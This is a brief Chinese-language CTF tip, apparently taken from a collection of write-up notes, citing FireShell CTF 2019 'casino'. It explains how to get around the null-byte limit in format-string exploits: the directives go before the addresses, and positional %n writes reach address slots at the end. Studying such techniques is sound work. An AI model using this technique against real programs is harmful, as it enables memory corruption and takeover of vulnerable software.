**关键洞察：** 格式化字符串的空字节限制只有在地址位于格式指令之前时才会造成问题。把指令放在前面，让 `printf` 在接触地址之前先解析它们，然后让 `%$n` 引用尾部的地址槽。

**参考：** FireShell CTF 2019 — casino，writeup 12916
